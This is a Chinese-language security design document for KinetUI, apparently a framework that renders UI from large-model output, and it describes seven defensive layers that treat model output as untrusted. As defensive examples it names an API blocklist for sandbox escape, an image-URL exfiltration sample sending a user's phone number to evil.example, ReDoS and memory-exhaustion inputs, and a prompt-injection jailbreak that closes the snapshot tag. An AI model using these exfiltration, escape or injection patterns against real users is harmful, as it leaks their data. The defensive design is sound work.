# 七层纵深安全模型

KinetUI 默认按「**大模型输出不可信**」的零信任假设设计，部署了七层相互独立的纵深防御：

## 1. 严格组件目录白名单
`src/shared/catalog.ts`、`compile.ts` 与 `mdx-eval.ts` 在 `compile` 和 `mdx` 双模式下一致剥离任何未注册标签（如 `<script>`、`<iframe>`、原始 `<img>`）、未声明属性、非法字面量与越界枚举值。

## 2. 流式编译期 AST 安全扫描
`validateMdx()` 与流式编译器在解析每个表达式与语句时同步拦截黑名单能力：
- 动态加载与原型逃逸：`import()`、`delete`、任意 `new`、`.constructor`、`.__proto__`、`.prototype`
- 网络与宿主逃逸：`fetch`、`XMLHttpRequest`、`WebSocket`、`WebTransport`、`EventSource`、`BroadcastChannel`、`postMessage`、`self`、`window`、`globalThis`、`document`、`navigator`、`location`、`localStorage`、`sessionStorage`、`indexedDB`、`eval`、`Function`、`Proxy`、`Reflect`、`process`

## 3. 零 `eval` 受限 AST 解释器与抗 DoS 配额
所有表达式与编译后程序均在纯 TypeScript AST 解释器（`safe-expr.ts`）中求值，**绝不调用 `eval` 或 `new Function`**，宿主站点无需开放 CSP `'unsafe-eval'`。

内置同步资源配额，彻底阻断恶意/失控表达式引发的 DoS 与 OOM：

| 防护项 | 默认上限 | 防御目标 |
| --- | --- | --- |
| `maxSteps` | `25,000` 步 | 约 1 ms 内同步中断 `while (true) {}` 死循环 |
| `maxCallDepth` | `64` 层 | 防止无限递归爆栈 |
| `maxStringLength` | `100,000` 字符 | 覆盖 `+`、`+=`、模板字符串、`repeat`、`padStart`/`padEnd`、`join`、`JSON.stringify`，阻断 30 步倍增字符串炸弹 |
| `maxArrayLength` | `10,000` 元素 | 覆盖数组字面量、spread、`Array.from`、`concat`，阻断 `Array.from({ length: 1e9 })` OOM |
| `maxRegexLength` + ReDoS 检查 | `256` 字符 | 静态拦截超长正则与嵌套量词 ReDoS 模式（如 `/(a+)+$/`） |
| 编译器 `ResourceLimits` | 源码 256 KB / 深度 48 / 4,000 节点 | 阻断超深嵌套或超大体积输入拖垮服务端 |

::: danger 不可吞没的安全异常
用户代码中的 `try { ... } catch {}` **无法捕获** `SafeSecurityError` 与 `WatchdogStepError`——安全与超时异常始终强制穿透终止。
:::

## 4. 原型链封锁的共享 Web Worker + 800 ms 看门狗
`src/runtime/worker.ts` 在执行 `lockdown()` 之前将真实的 `self.postMessage` 捕获进模块私有闭包，随后沿整个 `WorkerGlobalScope` 原型链把网络、存储、定时器与全局 `postMessage` 全部设为 `{ value: undefined, writable: false, configurable: false }`（彻底挫败 `delete self.fetch` 与伪造 `{ type: "action" }`）。

多张卡片复用同一个共享 Worker，握手完成后启用 800 ms 硬件看门狗，异常时自动重建并降级展示高保真 `fallbackMarkdown`。

## 5. 用户手势门控、白名单与真幂等
- `GenUI.*` 动作仅允许在真实用户点击/提交回调中触发；`openUrl` 强校验安全协议，拦截 `javascript:` / `data:` / `vbscript:`。
- `SurfaceOptions.actions`（`ActionCatalog`）与 `SurfaceOptions.queries`（`QueryCatalog`）在宿主回调执行前强校验名称白名单与参数 Schema。

## 6. `strict-bindings` 防数据外传与敏感状态脱敏
- **防外传媒体策略**：默认 `urlPolicy.allowedMediaOrigins = "strict-bindings"`，`<image>` / `<video>` / `<audio>` 仅允许同源相对路径、安全 `data:image/*` 或**原样存在于权威服务端 `bindings` / `componentResults` 中的 URL**，阻断通过拼装外链图片 URL 窃取用户敏感状态（如 `"https://evil.example/img?d=" + order.phone`）。
- **敏感状态脱敏**：`<input type="password">` 与 `<input sensitive>` 绑定状态绝不进入 `getState()`、持久化存储与 `<genui_state_snapshots>`；快照中的 `<`、`>`、`&` 统一做 Unicode 转义，防止 `</genui_state_snapshots>` 提示词注入越狱。

## 7. `<AppBlock>` 独立隔离沙箱
`<AppBlock>` 静态清洗外链与跳转标签，运行在不透明源 `<iframe sandbox="allow-scripts" referrerpolicy="no-referrer">` 中，并配合 `/iui-sandbox.html` 的 `CSP: default-src 'none'; connect-src 'none'; form-action 'none'; base-uri 'none'` 彻底断网隔离。
